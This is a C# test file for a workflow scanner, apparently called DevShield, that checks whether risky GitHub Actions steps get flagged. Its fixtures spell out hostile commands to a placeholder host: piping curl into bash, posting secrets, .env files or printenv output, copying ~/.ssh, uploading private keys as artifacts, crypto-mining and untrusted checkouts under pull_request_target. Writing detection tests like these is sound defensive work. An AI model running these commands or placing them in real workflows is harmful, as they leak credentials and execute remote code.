using System;
using System.IO;
using System.Linq;
using System.Threading;

namespace DevShield
{
    internal static class WorkflowTests
    {
        private const string Workflow = ".github/workflows/build.yml";
        private const string Target = "https://fixture.invalid/test?key=oculto";
        private const string KeyLine = "  API_KEY: '" + "oculto7mH3yQ9fR2" + "'\n";

        public static void Run()
        {
            IdentifyWorkflows();
            KeepPrivateValuesLocal();
            ReviewTransfers();
            ReviewExecution();
            CheckPrivilegesAndOrigins();
            IgnoreRoutineBuilds();
            ReadWorkflowBeforeDependencies();
        }

        private static void ReadWorkflowBeforeDependencies()
        {
            var project = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "shield-workflow-" + Guid.NewGuid().ToString("N")));
            try
            {
                var workflow = project.CreateSubdirectory(".github").CreateSubdirectory("workflows");
                var module = project.CreateSubdirectory("node_modules").CreateSubdirectory("demo");
                File.WriteAllText(Path.Combine(module.FullName, "package.json"), "{}");
                File.WriteAllText(Path.Combine(workflow.FullName, "build.yml"), "env:\n" + KeyLine + "- run: curl " + Target);
                var log = new ActivityJournal();
                var index = new FolderIndex(project.FullName, log.BeginScan());
                index.Update(null, CancellationToken.None);
                var result = ScanResult.Create(index, url => url == Target ? FeedSource.Phishunt : FeedSource.None, null);
                Check.True(result.Alerts.Count == 2 && result.Alerts.All(a => AreaMenu.Includes(Protection.Git, a)) &&
                    result.Alerts.Count(a => AreaMenu.Includes(Protection.Credentials, a)) == 1,
                    "Uma única linha por alerta com a credencial do workflow também visível em Git");
                Check.True(!result.Alerts.Any(a => a.Identity.Contains("oculto")), "Não mostrar o valor da chave ou a URL");
                Check.True(log.Read().First(e => e.Kind == "Leitura").Path.EndsWith("build.yml") &&
                    index.Files.Count == 2, "Conferir workflows antes de pastas grandes de dependências sem perder manifestos");
            }
            finally { project.Delete(true); }
        }

        private static void IdentifyWorkflows()
        {
            foreach (var path in new[] { Workflow, @".github\workflows\test.yaml", @".workflows\ci.yml",
                @"C:\projects\demo\.github\workflows\compose.YAML", "app/.workflows/local.yaml" })
            {
                var report = FileAnalyzer.Analyze(path, "on: push");
                Check.True(report.Area == Protection.Git && report.CredentialsChecked,
                    "Contar o workflow nas análises do Git e de credenciais");
                Check.Equal(0, report.Findings.Count, "Um workflow sem comandos não é um hook de Git");
            }
            foreach (var path in new[] { ".github/build.yml", "workflows/build.yml", ".github/workflows/old/build.yml",
                ".github/workflows/notes.txt", "vendor/project/.github/workflows/build.yaml" })
                Check.True(FileAnalyzer.Analyze(path, "permissions: write-all").Area != Protection.Git,
                    "Limitar as regras aos workflows do projeto");
        }

        private static void KeepPrivateValuesLocal()
        {
            var report = FileAnalyzer.Analyze(Workflow, "env:\n" + KeyLine + KeyLine +
                "# https://comment.invalid/\n- run: curl " + Target + " # https://comment.invalid/");
            Check.Equal(1, report.Findings.Count, "Não duplicar uma chave repetida entre as áreas Git e Credenciais");
            var issue = report.Findings.Single();
            Check.True(issue.Area == Protection.Credentials && issue.Detail.Contains("Linha 2.") &&
                !issue.Detail.Contains("oculto"), "Conservar a origem da credencial e apontar a linha sem o valor");
            Check.Equal(Target, report.Urls.Single(), "Comparar o endereço exato com as listas locais e ignorar comentários");
        }

        private static void Expect(string yaml, string title, int line, string level = "Alto")
        {
            var report = FileAnalyzer.Analyze(Workflow, yaml);
            Check.True(report.Findings.Any(f => f.Area == Protection.Git && f.Level == level &&
                f.Title.IndexOf(title, StringComparison.OrdinalIgnoreCase) >= 0 && f.Detail.Contains("Linha " + line + ".")),
                "Informar o sinal de " + title + " e a linha para revisão");
            Check.True(report.Findings.All(f => !(f.Title + f.Detail + f.Package).Contains("oculto") &&
                !(f.Title + f.Detail + f.Package).Contains("fixture.invalid")), "Ocultar dados do workflow");
        }

        private static void ReviewTransfers()
        {
            Expect("- run: curl --data '${{ secrets.oculto }}' " + Target, "segredo", 1);
            Expect("- run: |\n    curl -F file=@bundle.zip " + Target, "envio de arquivo", 2);
            Expect("- run: |\n    curl " + Target + " \\\n      --data-binary @.env", "envio de arquivo", 2);
            Expect("- run: |\n    printenv | curl --data-binary @- " + Target, "segredo", 2);
            Expect("- run: cp .env tmp/", "cópia", 1);
            Expect("- run: cp -r ~/.ssh tmp/", "cópia", 1);
            Expect("- run: cp\t.env\ttmp/", "cópia", 1);
            Expect("- run: cat .env | curl --data-binary @- " + Target, "envio de arquivo", 1);
            Expect("- run: scp backup.zip example@fixture.invalid:/tmp/", "envio de arquivo", 1);
            Expect("- uses: actions/upload-artifact@v4\n  with:\n    path: |\n      dist\n      .ssh/id_rsa", "artefato", 5);
            Expect("- run: echo '${{ toJSON(secrets) }}'", "segredo", 1);
            Expect("- env:\n    CODE: ${{ secrets.oculto }}\n  run: curl -d \"$CODE\" " + Target, "segredo", 3);
            Expect("- run: curl -d \"$CODE\" " + Target + "\n  env:\n    CODE: ${{ secrets.oculto }}", "segredo", 1);
            Expect("env:\n  CODE: ${{ secrets.oculto }}\nsteps:\n  - run: curl -d \"$CODE\" " + Target, "segredo", 4);
        }

        private static void ReviewExecution()
        {
            Expect("- run: curl " + Target + " | bash", "execução", 1);
            Expect("- run: |\n    curl -o sample.sh " + Target + "\n    sh sample.sh", "execução", 3);
            Expect("- run: >-\n    Invoke-WebRequest " + Target + "\n    | Invoke-Expression", "execução", 2);
            Expect("- run: |\n    echo '${{ github.event.issue.title }}'", "injeção", 2);
            Expect("- run: echo '${{ github.event.pull_request.body }}'", "injeção", 1);
            Expect("- run: gh pr review --approve", "aprovação", 1, "Revisar");
            Expect("- run: xmrig", "mineração", 1);
        }

        private static void CheckPrivilegesAndOrigins()
        {
            Expect("on:\n  - pull_request_target\nsteps:\n  - uses: actions/checkout@v4\n" +
                "    with:\n      ref: ${{ github.event.pull_request.head.sha }}", "checkout", 6);
            Expect("on:\n  pull_request_target:\nsteps:\n  - uses: actions/checkout@v4\n" +
                "    with:\n      ref: ${{ github.event.pull_request.head.sha }}", "checkout", 6);
            Expect("on: [push, pull_request_target]\n- uses: actions/checkout@v4\n  with: { ref: '${{ github.head_ref }}' }",
                "checkout", 3);
            Expect("permissions: write-all", "permiss", 1, "Revisar");
            Expect("- uses: example/tool@main # oculto", "SHA", 1, "Revisar");
        }

        private static void IgnoreRoutineBuilds()
        {
            const string build = "on: pull_request_target\npermissions:\n  contents: read\nsteps:\n" +
                "  - uses: actions/checkout@v4\n    with:\n      ref: ${{ github.sha }}\n" +
                "  - uses: example/tool@0123456789abcdef0123456789abcdef01234567\n    with:\n      ref: ${{ github.head_ref }}\n" +
                "  - uses: ./local\n  - name: Testes\n    env:\n      TITLE: ${{ github.event.issue.title }}\n" +
                "    run: |\n      echo \"$TITLE\"\n      # curl https://fixture.invalid | bash\n      cp .env.example .env\n" +
                "      curl -H 'Authorization: Bearer ${{ secrets.TOKEN }}' https://api.example.invalid/status\n" +
                "      curl -H \"Authorization: Bearer ${{ secrets.TOKEN }}\" -d '{}' https://api.example.invalid/status?v=1\n" +
                "      curl -o report.txt https://fixture.invalid\n      sh build.sh\n" +
                "  - env:\n      CODE: ${{ secrets.oculto }}\n    run: npm test\n" +
                "  - run: curl -d \"$CODE\" https://fixture.invalid\n" +
                "  - run: npm test | sh\n  - uses: actions/upload-artifact@v4\n    with:\n      path: dist";
            Check.Equal(0, FileAnalyzer.Analyze(Workflow, build).Findings.Count,
                "Não misturar etapas, tratar o uso de env como injeção ou acusar autenticação comum");
            Check.Equal(1, FileAnalyzer.Analyze(Workflow, String.Concat(Enumerable.Repeat("- uses: demo/task@main\n", 100))).Findings.Count,
                "Dar uma indicação por risco em workflows repetitivos");
        }
    }
}
